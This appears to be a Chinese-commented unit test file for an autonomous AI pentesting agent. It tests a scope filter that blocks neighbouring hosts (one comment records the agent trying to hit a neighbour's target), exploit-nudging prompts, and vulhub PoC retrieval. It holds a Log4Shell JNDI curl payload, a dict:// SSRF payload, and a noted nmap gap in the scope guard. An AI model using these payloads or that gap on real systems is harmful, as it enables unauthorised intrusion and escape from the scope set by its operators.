#!/usr/bin/env python3
import os
"""0927 四件套单测：从 attack.py 原文抠段 exec，测真代码非副本。"""
import re, sqlite3, sys

src = open(os.path.expanduser("~/lrn/ai/attack.py"), encoding="utf-8").read()

def seg(start_pat, end_pat):
    s = re.search(start_pat, src)
    e = re.search(end_pat, src[s.end():])
    return src[s.start(): s.end() + e.start()]

# ---- 抠 _BUD 常量+三函数 + _budget_tick + _xfield ----
ns = {"TARGET": "http://127.0.0.1:8983", "MAX_ROUNDS": 55, "_TEV": {}, "_HYP": [],
      "_defer_load": lambda: [], "sqlite3": sqlite3, "re": re}
class _GErr:
    def execute(self, q): raise sqlite3.Error("graph 不可用")
ns["_graph"] = lambda: _GErr()
exec(seg(r"_BUD = \{", r"def _hint_inject"), ns)          # 常量+_bud_class+_bud_mode
exec(seg(r"def _budget_tick", r"def _br_fini"), ns)       # _budget_tick 全体
exec(seg(r"def _xfield", r"def http_req"), ns)            # _xfield

# 1) _xfield：靶放行/邻居拦/公网放行/非 http 放行
xf = ns["_xfield"]
cases = [("http://127.0.0.1:8983/solr/admin/cores", False),
         ("http://127.0.0.1:18097/api/v2/auth/login", True),   # 8983 场偷分实弹
         ("http://localhost:8983/x", False), ("http://localhost:9999/x", True),
         ("http://192.168.0.5:8080/", True), ("http://10.0.0.1/", True),
         ("http://172.20.1.5/", True), ("http://172.32.1.5/", False),  # 172.32 非私网段
         ("https://raw.githubusercontent.com/x/y", False),      # 公网放行
         ("dict://127.0.0.1:11211/stats", False)]               # SSRF payload 内容非 http
for u, want in cases:
    got = xf(u)
    assert got == want, f"_xfield({u!r})={got} want {want}"
print("1) _xfield 11 例全过")

# 2) shell 闸正则：真实 8983 场命令谱
rx = re.compile(r"https?://[^\s'\"<>]+")
t1 = 'curl -s "http://127.0.0.1:8983/solr/demo/select?q=${jndi:ldap://127.0.0.1:1389/x}" | head'
u1 = rx.findall(t1)
assert len(u1) == 1 and not xf(u1[0]), f"靶+JNDI 混合 URL 误拦: {u1}"
t2 = "python3 -c \"import urllib.request\nbase='http://127.0.0.1:8983/solr/demo'\nfor p in ['/a','/b']: pass\""
assert not any(xf(u) for u in rx.findall(t2)), "python 脚本靶 URL 误拦"
t3 = 'curl -s -i http://127.0.0.1:18097/api/v2/auth/login | head'
assert any(xf(u) for u in rx.findall(t3)), "邻居 curl 未拦"
t4 = "nmap -sT -p 18097,8983 127.0.0.1"
assert not rx.findall(t4), "nmap 无 URL 应放行（已知缺口不扩栈）"
print("2) shell URL 闸 4 谱全过（nmap 裸扫为已知豁免面）")

# 3) _bud_class：shell_rc 分流
bc = ns["_bud_class"]
assert bc(["shell_rc"]) == "rc" and bc(["shell"]) == "ex"
assert bc(["http", "shell_rc"]) == "rc"
assert bc(["http", "shell"]) == "ex"
assert bc(["sqli_probe"]) == "ex"
print("3) _bud_class shell 分流全过")

# 4) _budget_tick：8090 场复现（60 轮纯 http 侦察，found=0 need=3）——强切令应反复注入且新文案在
msgs = []
bt = ns["_budget_tick"]
fires = 0
for i in range(1, 49):
    before = len(msgs)
    bt(i, msgs, ["http"], 0, 3)
    if len(msgs) > before and "EXPLOIT-SWITCH" in str(msgs[-1]):
        fires += 1
assert fires >= 2, f"强切令 {fires} 次（冷却4 应≥2）"
last = [m for m in msgs if "EXPLOIT-SWITCH" in m["content"]][-1]["content"]
assert "attack / ITSELF" in last and "@type" in last and "${jndi" in last, "新原语菜单缺项"
assert "0/3 findings" in last and "EXPLOIT-SWITCH #" in last, "战果计数/序号缺失"
print(f"4) _budget_tick 48 轮模拟：强切 {fires} 次，新文案（活面兜底+deser/JNDI 原语+计数）全过")

# 4b) graph 有活面时喂面（_BUD 等常量段须一并重 exec——dict(ns) 浅拷共享脏状态）
class FakeG:
    def execute(self, q): return [("GET /solr/admin/cores",), ("POST /",)]
ns2 = dict(ns); ns2["_graph"] = lambda: FakeG()
msgs2 = []
exec(seg(r"_BUD = \{", r"def _hint_inject"), ns2)
exec(seg(r"def _budget_tick", r"def _br_fini"), ns2)
for i in range(1, 30):
    ns2["_budget_tick"](i, msgs2, ["http"], 0, 3)
hit = [m for m in msgs2 if "EXPLOIT-SWITCH" in m["content"]]
assert hit and "GET /solr/admin/cores" in hit[-1]["content"], "图谱活面未进令"
print("4b) 图谱活面清单进强切令 ✓")

# 5) A：vulhub README 抽段（真文件真正则）
rd = open(os.path.expanduser("~/lrn/ai/rag_src/vulhub/log4j/CVE-2021-44228/README.zh-cn.md"), encoding="utf-8").read()
m = re.search(r"## 漏洞复现[\s\S]*", rd)
assert m and "${jndi:ldap://" in m.group(0) and "action=" in m.group(0) and len(m.group(0)) > 500
for d in ("weblogic/weak_password", "fastjson/1.2.24-rce"):
    assert re.search(r"## 漏洞复现[\s\S]*", open(os.path.expanduser(f"~/lrn/ai/rag_src/vulhub/{d}/README.zh-cn.md"), encoding="utf-8").read())
print("5) vulhub 三 README 复现段抽取全过（log4j 段含 action= 注入 PoC）")

# 6) A：指纹匹配逻辑（模拟 _env_brief 循环，b=Solr 首页体）
b = "<html><title>Solr Admin</title>Apache Solr</html>"
_VH_FP = {"solr": "log4j/CVE-2021-44228", "weblogic": "weblogic/weak_password"}
hit = [d for k, d in _VH_FP.items() if k in b.lower()]
assert hit == ["log4j/CVE-2021-44228"], hit
assert not [d for k, d in _VH_FP.items() if k in '{"age":25,"name":"Bob"}'], "fastjson 弱体不应误报"
print("6) 指纹对号：solr 命中 log4j / fastjson 裸 JSON 不误报 ✓")
print("ALL PASS")
